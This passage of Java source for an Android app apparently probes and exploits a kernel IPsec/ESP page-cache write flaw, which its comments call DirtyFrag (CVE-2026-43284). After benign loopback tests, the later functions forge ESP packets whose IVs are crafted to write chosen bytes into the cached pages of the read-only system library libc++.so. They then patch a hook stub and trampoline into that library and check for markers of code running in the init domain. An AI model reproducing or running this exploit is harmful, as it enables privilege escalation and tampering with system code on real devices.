            report.append("SKIPPED: IPsec public API requires Android API 28+");
            return report.toString();
        }

        IpSecManager manager = getSystemService(IpSecManager.class);
        if (manager == null) {
            report.append("SKIPPED: IpSecManager unavailable");
            return report.toString();
        }

        final InetAddress loopback;
        try {
            loopback = InetAddress.getByAddress(TEST_LOCAL);
        } catch (Exception e) {
            report.append("Loopback address setup failed: ").append(describe(e));
            return report.toString();
        }

        report.append("1. Plain UDP loopback: ");
        try (DatagramSocket socket = new DatagramSocket(new InetSocketAddress(loopback, 0))) {
            socket.setSoTimeout(LOOPBACK_TIMEOUT_MILLIS);
            sendAndVerifyLoopback(socket, loopback, PLAIN_LOOPBACK_PAYLOAD);
            report.append("PASS; 1 datagram sent and received\n");
        } catch (Exception e) {
            report.append("FAIL: ").append(describe(e)).append('\n');
            report.append("IPsec phase not attempted because the UDP baseline failed.");
            return report.toString();
        }

        IpSecManager.SecurityParameterIndex spi = null;
        IpSecManager.UdpEncapsulationSocket encapSocket = null;
        IpSecTransform transform = null;
        DatagramSocket protectedSocket = null;
        boolean transformApplied = false;
        byte[] encryptionKey = new byte[16];
        byte[] authenticationKey = new byte[32];

        try {
            SecureRandom random = new SecureRandom();
            random.nextBytes(encryptionKey);
            random.nextBytes(authenticationKey);

            spi = manager.allocateSecurityParameterIndex(loopback);
            encapSocket = manager.openUdpEncapsulationSocket();
            transform = new IpSecTransform.Builder(this)
                    .setEncryption(new IpSecAlgorithm(
                            IpSecAlgorithm.CRYPT_AES_CBC, encryptionKey))
                    .setAuthentication(new IpSecAlgorithm(
                            IpSecAlgorithm.AUTH_HMAC_SHA256, authenticationKey, 128))
                    .setIpv4Encapsulation(encapSocket, encapSocket.getPort())
                    .buildTransportModeTransform(loopback, spi);

            protectedSocket = new DatagramSocket(new InetSocketAddress(loopback, 0));
            protectedSocket.setSoTimeout(LOOPBACK_TIMEOUT_MILLIS);

            manager.applyTransportModeTransform(
                    protectedSocket, IpSecManager.DIRECTION_IN, transform);
            transformApplied = true;
            manager.applyTransportModeTransform(
                    protectedSocket, IpSecManager.DIRECTION_OUT, transform);

            report.append("2. Public-API UDP-encapsulated ESP loopback: ");
            sendAndVerifyLoopback(protectedSocket, loopback, IPSEC_LOOPBACK_PAYLOAD);
            report.append("PASS; 1 protected datagram sent and received\n");
        } catch (Exception e) {
            report.append("2. Public-API UDP-encapsulated ESP loopback: FAIL: ")
                    .append(describe(e)).append('\n');
        } finally {
            if (transformApplied && protectedSocket != null) {
                try {
                    manager.removeTransportModeTransforms(protectedSocket);
                    report.append("Transport policies removed from diagnostic socket.\n");
                } catch (Exception e) {
                    report.append("Transform removal failed: ").append(describe(e)).append('\n');
                }
            }
            if (protectedSocket != null) {
                protectedSocket.close();
                report.append("Diagnostic UDP socket closed.\n");
            }
            if (transform != null) {
                try {
                    transform.close();
                    report.append("Transform closed.\n");
                } catch (Exception e) {
                    report.append("Transform close failed: ").append(describe(e)).append('\n');
                }
            }
            if (encapSocket != null) {
                try {
                    encapSocket.close();
                    report.append("Encapsulation socket closed.\n");
                } catch (Exception e) {
                    report.append("Encapsulation socket close failed: ")
                            .append(describe(e)).append('\n');
                }
            }
            if (spi != null) {
                try {
                    spi.close();
                    report.append("SPI allocation closed.\n");
                } catch (Exception e) {
                    report.append("SPI close failed: ").append(describe(e)).append('\n');
                }
            }
            Arrays.fill(encryptionKey, (byte) 0);
            Arrays.fill(authenticationKey, (byte) 0);
        }

        report.append("Only loopback traffic was used; no raw/malformed/fragmented packet was built.\n");
        report.append("PASS confirms ordinary API loopback only, NOT DirtyFrag or root access.");
        return report.toString();
    }

    private String fileBackedUdpProbe() {
        StringBuilder report = new StringBuilder(readOnlyProbe());
        report.append("\n\nFILE-BACKED UDP SENDFILE LOOPBACK (user-initiated)\n");
        report.append("Scope: app-private temporary file -> 127.0.0.1 UDP; no IPsec/ESP.\n");
        if (!NATIVE_PROBE_AVAILABLE) {
            report.append("SKIPPED: native probe library unavailable: ")
                    .append(NATIVE_PROBE_LOAD_ERROR).append('\n');
            return report.toString();
        }
        try {
            report.append(runFileBackedUdpProbe(getCacheDir().getAbsolutePath()));
        } catch (Exception e) {
            report.append("Probe wrapper failed: ").append(describe(e)).append('\n');
        }
        report.append("This is not an ESP/page-cache exploit test and does NOT establish DirtyFrag.\n");
        return report.toString();
    }

    /** Mirror the report to logcat (chunked) and to cacheDir/last-report.txt. */
    private void publishReport(String report) {
        android.util.Log.i("P780PROBE", "----BEGIN----");
        final int chunk = 2500;
        for (int i = 0; i < report.length(); i += chunk) {
            android.util.Log.i("P780PROBE",
                    report.substring(i, Math.min(report.length(), i + chunk)));
        }
        android.util.Log.i("P780PROBE", "----END----");
        try (java.io.FileWriter writer = new java.io.FileWriter(
                new java.io.File(getCacheDir(), "last-report.txt"))) {
            writer.write(report);
        } catch (Exception e) {
            android.util.Log.w("P780PROBE", "report file write failed: " + e);
        }
    }

    private native String runValidEspSend(
            String path, int spi, int encapPort, byte[] iv, byte[] icv, byte[] expected);

    /**
     * Valid-ESP acceptance test. Builds a well-formed transport-mode payload,
     * encrypts it with the SA keys, computes a correct ICV (both the plain and
     * the ESN layout), splices the ciphertext from an app-private file, and
     * asks whether the kernel accepts the packet and whether the file page now
     * holds the plaintext we expect.
     */
    private String validEspProbe(IpSecManager manager, InetAddress loopback,
            IpSecTransform transform, IpSecManager.SecurityParameterIndex spi,
            IpSecManager.UdpEncapsulationSocket encap,
            byte[] encryptionKey, byte[] authenticationKey) {
        StringBuilder report = new StringBuilder("VALID-ESP ACCEPTANCE TEST (v0.5)\n");
        DatagramSocket protectedSocket = null;
        java.io.File target = new java.io.File(getCacheDir(), "p780-valid-esp.bin");
        try {
            protectedSocket = new DatagramSocket(new InetSocketAddress(loopback, 0));
            protectedSocket.setSoTimeout(2500);
            manager.applyTransportModeTransform(
                    protectedSocket, IpSecManager.DIRECTION_IN, transform);
            int innerPort = protectedSocket.getLocalPort();
            report.append("Inbound transform applied; inner UDP port ")
                    .append(innerPort).append('\n');

            byte[] payload = "P780-VALID-ESP".getBytes(StandardCharsets.US_ASCII);
            ByteBuffer seg = ByteBuffer.allocate(8 + payload.length).order(ByteOrder.BIG_ENDIAN);
            seg.putShort((short) 4500);
            seg.putShort((short) innerPort);
            seg.putShort((short) (8 + payload.length));
            seg.putShort((short) 0);
            seg.put(payload);
            byte[] segment = seg.array();

            int pad = (16 - ((segment.length + 2) % 16)) % 16;
            byte[] plain = new byte[segment.length + pad + 2];
            System.arraycopy(segment, 0, plain, 0, segment.length);
            plain[segment.length + pad] = (byte) pad;
            plain[segment.length + pad + 1] = 17;

            byte[] iv = new byte[16];
            new SecureRandom().nextBytes(iv);
            Cipher cipher = Cipher.getInstance("AES/CBC/NoPadding");
            cipher.init(Cipher.ENCRYPT_MODE,
                    new SecretKeySpec(encryptionKey, "AES"), new IvParameterSpec(iv));
            byte[] ciphertext = cipher.doFinal(plain);

            try (java.io.FileOutputStream out = new java.io.FileOutputStream(target)) {
                out.write(ciphertext);
            }
            report.append("Ciphertext file: ").append(ciphertext.length)
                    .append(" bytes; plaintext ").append(plain.length).append(" bytes\n");

            byte[] header = new byte[8];
            int value = spi.getSpi();
            header[0] = (byte) (value >>> 24);
            header[1] = (byte) (value >>> 16);
            header[2] = (byte) (value >>> 8);
            header[3] = (byte) value;
            header[7] = 1;

            boolean accepted = false;
            for (boolean esn : new boolean[] {false, true}) {
                Mac mac = Mac.getInstance("HmacSHA256");
                mac.init(new SecretKeySpec(authenticationKey, "HmacSHA256"));
                mac.update(header);
                mac.update(iv);
                mac.update(ciphertext);
                if (esn) {
                    mac.update(new byte[4]);  // high-order sequence number from SA state
                }
                byte[] icv = Arrays.copyOf(mac.doFinal(), 16);

                report.append("ESN layout=").append(esn).append(": ");
                report.append(runValidEspSend(target.getAbsolutePath(),
                        spi.getSpi(), encap.getPort(), iv, icv, plain));

                byte[] buf = new byte[512];
                DatagramPacket packet = new DatagramPacket(buf, buf.length);
                try {
                    protectedSocket.receive(packet);
                    byte[] got = Arrays.copyOf(buf, packet.getLength());
                    report.append("  receive: PASS, ").append(got.length)
                            .append(" bytes, payload match=")
                            .append(Arrays.equals(got, payload)).append('\n');
                    accepted = true;
                    break;
                } catch (java.net.SocketTimeoutException timeout) {
                    report.append("  receive: timeout (not accepted)\n");
                }
            }
            report.append(accepted
                    ? "RESULT: the SA accepted a forged valid ESP packet.\n"
                    : "RESULT: neither ICV layout was accepted.\n");
        } catch (Exception e) {
            report.append("valid-ESP probe failed: ").append(describe(e)).append('\n');
        } finally {
            if (protectedSocket != null) {
                try {
                    manager.removeTransportModeTransforms(protectedSocket);
                } catch (Exception ignored) {
                    // socket may already be gone
                }
                protectedSocket.close();
            }
            if (target.exists() && !target.delete()) {
                report.append("warning: ciphertext file not deleted\n");
            }
        }
        return report.toString();
    }

    private native String runStubSelfTest();

    private native String runSysWriteProbe(String path, int offset, int spi,
            int encapPort, int seq, byte[] iv, byte[] tail, byte[] icv);

    private native String spawnOrphan();

    /**
     * v0.6: write into the page cache of a read-only system library.
     *
     * The ciphertext block is the library's own content, so the plaintext is
     * chosen through the IV: IV = AES_dec(C) XOR desired. The second block is
     * our own ciphertext chosen to decrypt to a valid ESP trailer, which lets
     * the kernel accept the packet and therefore perform the in-place write.
     *
     * Target is an unused 1031-byte zero run in .rodata (0x335d0), so the marker
     * cannot affect any code or string.
     */
    private String sysWriteProbe() {
        StringBuilder report = new StringBuilder(readOnlyProbe());
        report.append("\n\nSYSTEM-FILE PAGE-CACHE WRITE (v0.6)\n");
        final String targetPath = "/system/lib64/libc++.so";
        final int targetOffset = 0x335d0;
        String mode = getIntent() == null ? null : getIntent().getStringExtra("marker");
        final boolean restore = "zero".equals(mode);
        final byte[] marker = restore
                ? new byte[16]
                : "P780-SYS-WRITE!!".getBytes(StandardCharsets.US_ASCII);
        report.append(restore ? "mode: restore zeros\n" : "mode: write marker\n");

        IpSecManager manager = getSystemService(IpSecManager.class);
        if (manager == null) {
            report.append("SKIPPED: IpSecManager unavailable\n");
            return report.toString();
        }
        IpSecManager.SecurityParameterIndex spi = null;
        IpSecManager.UdpEncapsulationSocket encap = null;
        IpSecTransform transform = null;
        byte[] encKey = new byte[16];
        byte[] authKey = new byte[32];

        try {
            InetAddress loopback = InetAddress.getByAddress(TEST_LOCAL);
            SecureRandom random = new SecureRandom();
            random.nextBytes(encKey);
            random.nextBytes(authKey);

            byte[] c1 = new byte[16];
            try (java.io.RandomAccessFile raf = new java.io.RandomAccessFile(targetPath, "r")) {
                raf.seek(targetOffset);
                raf.readFully(c1);
            }
            report.append("Original 16 bytes at 0x")
                    .append(Integer.toHexString(targetOffset)).append(": ")
                    .append(hex(c1)).append('\n');

            Cipher ecbDec = Cipher.getInstance("AES/ECB/NoPadding");
            ecbDec.init(Cipher.DECRYPT_MODE, new SecretKeySpec(encKey, "AES"));
            byte[] dec1 = ecbDec.doFinal(c1);
            byte[] iv = new byte[16];
            for (int i = 0; i < 16; i++) {
                iv[i] = (byte) (dec1[i] ^ marker[i]);
            }

            // Plaintext of the trailing block: 14 zero padding bytes, padlen 14, next header UDP.
            byte[] p2 = new byte[16];
            p2[14] = 14;
            p2[15] = 17;
            byte[] x2 = new byte[16];
            for (int i = 0; i < 16; i++) {
                x2[i] = (byte) (p2[i] ^ c1[i]);
            }
            Cipher ecbEnc = Cipher.getInstance("AES/ECB/NoPadding");
            ecbEnc.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(encKey, "AES"));
            byte[] c2 = ecbEnc.doFinal(x2);

            spi = manager.allocateSecurityParameterIndex(loopback);
            encap = manager.openUdpEncapsulationSocket();
            transform = new IpSecTransform.Builder(this)
                    .setEncryption(new IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, encKey))
                    .setAuthentication(new IpSecAlgorithm(
                            IpSecAlgorithm.AUTH_HMAC_SHA256, authKey, 128))
                    .setIpv4Encapsulation(encap, encap.getPort())
                    .buildTransportModeTransform(loopback, spi);

            byte[] header = new byte[8];
            int value = spi.getSpi();
            header[0] = (byte) (value >>> 24);
            header[1] = (byte) (value >>> 16);
            header[2] = (byte) (value >>> 8);
            header[3] = (byte) value;
            header[7] = 1;

            Mac mac = Mac.getInstance("HmacSHA256");
            mac.init(new SecretKeySpec(authKey, "HmacSHA256"));
            mac.update(header);
            mac.update(iv);
            mac.update(c1);
            mac.update(c2);
            byte[] icv = Arrays.copyOf(mac.doFinal(), 16);

            report.append(runSysWriteProbe(targetPath, targetOffset,
                    spi.getSpi(), encap.getPort(), 1, iv, c2, icv));

            byte[] after = new byte[16];
            try (java.io.RandomAccessFile raf = new java.io.RandomAccessFile(targetPath, "r")) {
                raf.seek(targetOffset);
                raf.readFully(after);
            }
            report.append("Bytes after write: ").append(hex(after)).append('\n');
            boolean ok = Arrays.equals(after, marker);
            report.append(ok
                    ? "VERDICT S: SYSTEM-FILE PAGE CACHE WRITTEN. Read-only library now "
                      + "reads back our marker; reboot restores it.\n"
                    : "VERDICT S: marker not observed in the system library.\n");
        } catch (Exception e) {
            report.append("system-file probe failed: ").append(describe(e)).append('\n');
        } finally {
            if (transform != null) {
                try {
                    transform.close();
                } catch (Exception ignored) {
                }
            }
            if (encap != null) {
                try {
                    encap.close();
                } catch (Exception ignored) {
                }
            }
            if (spi != null) {
                try {
                    spi.close();
                } catch (Exception ignored) {
                }
            }
            Arrays.fill(encKey, (byte) 0);
            Arrays.fill(authKey, (byte) 0);
        }
        report.append("No file on disk was modified; only this boot's page cache.\n");
        return report.toString();
    }


    /** Write one 16-byte block into a readable file's page cache; returns next seq or -1. */
    private int writeBlock(StringBuilder report, String lib, int offset, byte[] desired,
            int seq, int spi, int port, byte[] encKey, byte[] authKey) {
        String at = "0x" + Integer.toHexString(offset);
        try {
            byte[] c1 = new byte[16];
            try (java.io.RandomAccessFile raf = new java.io.RandomAccessFile(lib, "r")) {
                raf.seek(offset);
                raf.readFully(c1);
            }
            Cipher dec = Cipher.getInstance("AES/ECB/NoPadding");
            dec.init(Cipher.DECRYPT_MODE, new SecretKeySpec(encKey, "AES"));
            byte[] d1 = dec.doFinal(c1);
            byte[] iv = new byte[16];
            for (int i = 0; i < 16; i++) {
                iv[i] = (byte) (d1[i] ^ desired[i]);
            }
            byte[] p2 = new byte[16];
            p2[14] = 14;
            p2[15] = 17;
            byte[] x2 = new byte[16];
            for (int i = 0; i < 16; i++) {
                x2[i] = (byte) (p2[i] ^ c1[i]);
            }
            Cipher enc = Cipher.getInstance("AES/ECB/NoPadding");
            enc.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(encKey, "AES"));
            byte[] c2 = enc.doFinal(x2);

            byte[] header = new byte[8];
            header[0] = (byte) (spi >>> 24);
            header[1] = (byte) (spi >>> 16);
            header[2] = (byte) (spi >>> 8);
            header[3] = (byte) spi;
            header[4] = (byte) (seq >>> 24);
            header[5] = (byte) (seq >>> 16);
            header[6] = (byte) (seq >>> 8);
            header[7] = (byte) seq;

            Mac mac = Mac.getInstance("HmacSHA256");
            mac.init(new SecretKeySpec(authKey, "HmacSHA256"));
            mac.update(header);
            mac.update(iv);
            mac.update(c1);
            mac.update(c2);
            byte[] icv = Arrays.copyOf(mac.doFinal(), 16);

            report.append(runSysWriteProbe(lib, offset, spi, port, seq, iv, c2, icv));

            byte[] after = new byte[16];
            try (java.io.RandomAccessFile raf = new java.io.RandomAccessFile(lib, "r")) {
                raf.seek(offset);
                raf.readFully(after);
            }
            if (Arrays.equals(after, desired)) {
                report.append("  block ").append(at).append(": OK\n");
                return seq + 1;
            }
            report.append("  block ").append(at).append(": MISMATCH ").append(hex(after)).append('\n');
        } catch (Exception e) {
            report.append("  block ").append(at).append(" failed: ").append(describe(e)).append('\n');
        }
        return -1;
    }

    private String checkProbe() {
        StringBuilder report = new StringBuilder(readOnlyProbe());
        report.append("\n\nMARKER CHECK\n");
        String[] probes = {
                "/dev/p780_ctrl_once",
                "/dev/p780_installd_once",
                "/dev/p780_installd_marker",
                "/dev/p780_installd_exec_failed",
                "/dev/p780_probe_once",
                "/dev/p780_netd_once",
                "/dev/p780_adbd_once",
                "/metadata/p780_meta",
                "/metadata/p780_installd_marker",
        };
        for (String probe : probes) {
            java.io.File f = new java.io.File(probe);
            report.append("  ").append(probe).append(": ")
                    .append(f.exists() ? "PRESENT" : "absent");
            if (f.exists()) {
                report.append(" (").append(f.length()).append(" bytes)");
            }
            report.append('\n');
        }
        return report.toString();
    }

    private String patchProbe() {
        StringBuilder report = new StringBuilder(readOnlyProbe());
        report.append("\n\nLIBC++ SENTRY HOOK PATCH (v0.7)\n");
        byte[] stub = PatchData.stub();
        byte[] entry = PatchData.entry();
        byte[] origStub;
        byte[] origEntry;
        try (java.io.RandomAccessFile raf =
                     new java.io.RandomAccessFile(PatchData.LIB, "r")) {
            long len = raf.length();
            report.append("target: ").append(PatchData.LIB)
                    .append(" (").append(len).append(" bytes), entry 0x")
                    .append(Integer.toHexString(PatchData.SENTRY)).append('\n');
            origEntry = new byte[16];
            raf.seek(PatchData.SENTRY);
            raf.readFully(origEntry);
            if (!hex(origEntry).equals(PatchData.PROLOGUE_HEX)) {
                return report.append("ABORT: sentry prologue differs: ")
                        .append(hex(origEntry)).append('\n').toString();
            }
            origStub = new byte[stub.length];
            raf.seek(PatchData.STUB_SITE);
            raf.readFully(origStub);
        } catch (Exception e) {
            return report.append("ABORT: cannot read library: ").append(describe(e)).toString();
        }

        try (java.io.FileOutputStream out = new java.io.FileOutputStream(
                new java.io.File(getCacheDir(), "esp_orig.bin"))) {
            out.write(origStub);
            out.write(origEntry);
            report.append("backup of original bytes saved: cache/esp_orig.bin\n");
        } catch (Exception e) {
            return report.append("ABORT: cannot save backup: ").append(describe(e)).toString();
        }

        IpSecManager manager = getSystemService(IpSecManager.class);
        if (manager == null) {
            return report.append("SKIPPED: IpSecManager unavailable\n").toString();
        }
        IpSecManager.SecurityParameterIndex spi = null;
        IpSecManager.UdpEncapsulationSocket encap = null;
        IpSecTransform transform = null;
        byte[] encKey = new byte[16];
        byte[] authKey = new byte[32];
        try {
            InetAddress loopback = InetAddress.getByAddress(TEST_LOCAL);
            SecureRandom random = new SecureRandom();
            random.nextBytes(encKey);
            random.nextBytes(authKey);
            spi = manager.allocateSecurityParameterIndex(loopback);
            encap = manager.openUdpEncapsulationSocket();
            transform = new IpSecTransform.Builder(this)
                    .setEncryption(new IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, encKey))
                    .setAuthentication(new IpSecAlgorithm(
                            IpSecAlgorithm.AUTH_HMAC_SHA256, authKey, 128))
                    .setIpv4Encapsulation(encap, encap.getPort())
                    .buildTransportModeTransform(loopback, spi);

            int seq = 1;
            report.append("writing stub (").append(stub.length).append(" bytes) at 0x")
                    .append(Integer.toHexString(PatchData.STUB_SITE)).append('\n');
            for (int i = 0; i < stub.length && seq > 0; i += 16) {
                byte[] block = Arrays.copyOfRange(stub, i, i + 16);
                seq = writeBlock(report, PatchData.LIB, PatchData.STUB_SITE + i,
                        block, seq, spi.getSpi(), encap.getPort(), encKey, authKey);
            }
            if (seq > 0) {
                report.append("writing entry trampoline at 0x")
                        .append(Integer.toHexString(PatchData.SENTRY)).append('\n');
                seq = writeBlock(report, PatchData.LIB, PatchData.SENTRY, entry,
                        seq, spi.getSpi(), encap.getPort(), encKey, authKey);
            }
            if (seq < 0) {
                return report.append("PATCH FAILED; originals saved for rollback\n").toString();
            }
            report.append("all blocks written; triggering orphan reap\n");
            report.append(spawnOrphan());
            try {
                Thread.sleep(3000);
            } catch (InterruptedException ignored) {
                Thread.currentThread().interrupt();
            }
            String[] probes = {
                    "/dev/p780_init_marker",
                    "/dev/p780_cap_exec",
                    "/dev/p780_exec_failed",
                    "/data/local/tmp/p780_cap_data",
                    "/data/local/tmp/p780_cap_exec",
            };
            boolean anyMarker = false;
            for (String probe : probes) {
                java.io.File f = new java.io.File(probe);
                boolean exists = f.exists();
                String content = "";
                if (exists) {
                    anyMarker = true;
                    try (java.io.FileInputStream in = new java.io.FileInputStream(f)) {
                        byte[] buf = new byte[64];
                        int n = in.read(buf);
                        if (n > 0) {
                            content = new String(buf, 0, n, StandardCharsets.UTF_8).trim();
                        }
                    } catch (Exception e) {
                        content = "(unreadable: " + describe(e) + ")";
                    }
                }
                report.append("  ").append(probe).append(": ")
                        .append(exists ? "PRESENT" : "absent")
                        .append(content.isEmpty() ? "" : " -> " + content)
                        .append('\n');
            }
            report.append(anyMarker
                    ? "RESULT: init-domain actions ran; see per-path outcomes above.\n"
                    : "RESULT: no marker at all; hook may not have run.\n");
        } catch (Exception e) {
            report.append("patch failed: ").append(describe(e)).append('\n');
        } finally {
            if (transform != null) { try { transform.close(); } catch (Exception ignored) { } }
            if (encap != null) { try { encap.close(); } catch (Exception ignored) { } }
            if (spi != null) { try { spi.close(); } catch (Exception ignored) { } }
            Arrays.fill(encKey, (byte) 0);
            Arrays.fill(authKey, (byte) 0);
        }
        return report.toString();
    }

    private String unpatchProbe() {
        StringBuilder report = new StringBuilder(readOnlyProbe());
        report.append("\n\nLIBC++ HOOK ROLLBACK (v0.7)\n");
        // Split the backup by its own length so a different stub version can
        // still be rolled back (last 16 bytes are the entry trampoline).
        byte[] saved = new byte[8192];
        try (java.io.FileInputStream in = new java.io.FileInputStream(
                new java.io.File(getCacheDir(), "esp_orig.bin"))) {
            int read = 0;
            while (read < saved.length) {
                int n = in.read(saved, read, saved.length - read);
                if (n <= 0) {
                    break;
                }
                read += n;
            }
            if (read < 32) {
                return report.append("ABORT: backup incomplete\n").toString();
            }
            saved = Arrays.copyOf(saved, read);
        } catch (Exception e) {
            return report.append("ABORT: no backup: ").append(describe(e)).toString();
        }

        IpSecManager manager = getSystemService(IpSecManager.class);
        IpSecManager.SecurityParameterIndex spi = null;
        IpSecManager.UdpEncapsulationSocket encap = null;
        IpSecTransform transform = null;
        byte[] encKey = new byte[16];
        byte[] authKey = new byte[32];
        try {
            InetAddress loopback = InetAddress.getByAddress(TEST_LOCAL);
            SecureRandom random = new SecureRandom();
            random.nextBytes(encKey);
            random.nextBytes(authKey);
            spi = manager.allocateSecurityParameterIndex(loopback);
            encap = manager.openUdpEncapsulationSocket();
            transform = new IpSecTransform.Builder(this)
                    .setEncryption(new IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, encKey))
                    .setAuthentication(new IpSecAlgorithm(
                            IpSecAlgorithm.AUTH_HMAC_SHA256, authKey, 128))
                    .setIpv4Encapsulation(encap, encap.getPort())
                    .buildTransportModeTransform(loopback, spi);

            int seq = 1;
            int stubLen = saved.length - 16;
            report.append("restoring entry first (stub ").append(stubLen).append(" bytes)\n");
            seq = writeBlock(report, PatchData.LIB, PatchData.SENTRY,
                    Arrays.copyOfRange(saved, stubLen, stubLen + 16),
                    seq, spi.getSpi(), encap.getPort(), encKey, authKey);
            for (int i = 0; i < stubLen && seq > 0; i += 16) {
                seq = writeBlock(report, PatchData.LIB, PatchData.STUB_SITE + i,
                        Arrays.copyOfRange(saved, i, i + 16),
                        seq, spi.getSpi(), encap.getPort(), encKey, authKey);
            }
            report.append(seq > 0 ? "ROLLBACK COMPLETE\n" : "ROLLBACK FAILED\n");
        } catch (Exception e) {
            report.append("rollback failed: ").append(describe(e)).append('\n');
        } finally {
            if (transform != null) { try { transform.close(); } catch (Exception ignored) { } }
            if (encap != null) { try { encap.close(); } catch (Exception ignored) { } }
            if (spi != null) { try { spi.close(); } catch (Exception ignored) { } }
            Arrays.fill(encKey, (byte) 0);
            Arrays.fill(authKey, (byte) 0);
        }
        return report.toString();
    }

    private static String hex(byte[] data) {
        StringBuilder out = new StringBuilder(data.length * 2);
        for (byte b : data) {
            out.append(String.format("%02x", b));
        }
        return out.toString();
    }

    private native String runFileBackedUdpProbe(String cacheDirPath);

    /**
     * v0.4: DirtyFrag (CVE-2026-43284) page-cache write probe.
     *
     * Installs a transport-mode ESP SA with UDP encapsulation through the public
     * IpSecManager API, then asks the native layer to splice one app-private
     * read-only file page behind a forged ESP header and send it to the local
     * encapsulation port. A changed read-back means esp_input() decrypted in
     * place on top of a spliced page-cache page.
     *
     * Only the app's own file is involved; no system file is opened for writing
     * and no privilege-escalation step runs.
     */
    private String espPageCacheProbe() {
        StringBuilder report = new StringBuilder(readOnlyProbe());
        report.append("\n\nESP PAGE-CACHE WRITE PROBE v0.4 (user-initiated)\n");
        report.append("Scope: one app-private 0444 file and one forged ESP-in-UDP "
                + "datagram to 127.0.0.1.\n");
        if (!NATIVE_PROBE_AVAILABLE) {
            report.append("SKIPPED: native probe library unavailable: ")
                    .append(NATIVE_PROBE_LOAD_ERROR).append('\n');
            return report.toString();
        }
        if (Build.VERSION.SDK_INT < 28) {
            report.append("SKIPPED: IPsec public API requires Android API 28+");
            return report.toString();
        }

        IpSecManager manager = getSystemService(IpSecManager.class);
        if (manager == null) {
            report.append("SKIPPED: IpSecManager unavailable");
            return report.toString();
        }

        IpSecManager.SecurityParameterIndex spi = null;
        IpSecManager.UdpEncapsulationSocket encap = null;
        IpSecTransform transform = null;
        byte[] encryptionKey = new byte[16];
        byte[] authenticationKey = new byte[32];

        try {
            InetAddress loopback = InetAddress.getByAddress(TEST_LOCAL);
            SecureRandom random = new SecureRandom();
            random.nextBytes(encryptionKey);
            random.nextBytes(authenticationKey);

            spi = manager.allocateSecurityParameterIndex(loopback);
            encap = manager.openUdpEncapsulationSocket();
            transform = new IpSecTransform.Builder(this)
                    .setEncryption(new IpSecAlgorithm(
                            IpSecAlgorithm.CRYPT_AES_CBC, encryptionKey))
                    .setAuthentication(new IpSecAlgorithm(
                            IpSecAlgorithm.AUTH_HMAC_SHA256, authenticationKey, 128))
                    .setIpv4Encapsulation(encap, encap.getPort())
                    .buildTransportModeTransform(loopback, spi);

            report.append("SA installed via public API: SPI 0x")
                    .append(Integer.toHexString(spi.getSpi()))
                    .append(", UDP encap port ").append(encap.getPort())
                    .append(", AES-CBC-128 + HMAC-SHA256-128\n");
            // Keep the SA alive long enough for an outside dumpsys to observe it.
            android.util.Log.i("P780PROBE", "SA-READY SPI=0x"
                    + Integer.toHexString(spi.getSpi()) + " port=" + encap.getPort());
            report.append(runEspPageCacheProbe(
                    getCacheDir().getAbsolutePath(), spi.getSpi(), encap.getPort()));
            report.append("\n");
            report.append(runEspSendfileProbe(
                    getCacheDir().getAbsolutePath(), spi.getSpi(), encap.getPort()));
            report.append("\n");
            report.append(validEspProbe(manager, loopback, transform,
                    spi, encap, encryptionKey, authenticationKey));
        } catch (Exception e) {
            report.append("Probe failed: ").append(describe(e)).append('\n');
        } finally {
            if (transform != null) {
                try {
                    transform.close();
                    report.append("Transform closed.\n");
                } catch (Exception e) {
                    report.append("Transform close failed: ").append(describe(e)).append('\n');
                }
            }
            if (encap != null) {
                try {
                    encap.close();
                    report.append("Encapsulation socket closed.\n");
                } catch (Exception e) {
                    report.append("Encapsulation socket close failed: ")
                            .append(describe(e)).append('\n');
                }
            }
            if (spi != null) {
                try {
                    spi.close();
                    report.append("SPI released.\n");
                } catch (Exception e) {
                    report.append("SPI close failed: ").append(describe(e)).append('\n');
                }
            }
            Arrays.fill(encryptionKey, (byte) 0);
            Arrays.fill(authenticationKey, (byte) 0);
        }

        report.append("Only an app-private file was targeted; no system file, "
                + "kernel module or root step was involved.\n");
        return report.toString();
    }

    private native String runEspPageCacheProbe(
            String cacheDirPath, int spi, int encapPort);

    private native String runEspSendfileProbe(
            String cacheDirPath, int spi, int encapPort);

    private static void sendAndVerifyLoopback(
            DatagramSocket socket, InetAddress loopback, byte[] payload) throws Exception {
        int port = socket.getLocalPort();
        DatagramPacket outbound = new DatagramPacket(payload, payload.length, loopback, port);
        socket.send(outbound);

        byte[] received = new byte[payload.length + 1];
        DatagramPacket inbound = new DatagramPacket(received, received.length);
        socket.receive(inbound);
        if (!inbound.getAddress().isLoopbackAddress()
                || inbound.getPort() != port
                || inbound.getLength() != payload.length
                || !Arrays.equals(payload, Arrays.copyOf(received, inbound.getLength()))) {
            throw new IllegalStateException("loopback payload/source mismatch");
        }
    }

    private static String describe(Exception e) {
        String message = e.getMessage();
        return e.getClass().getSimpleName()
                + (message == null ? "" : ": " + message);
    }
}

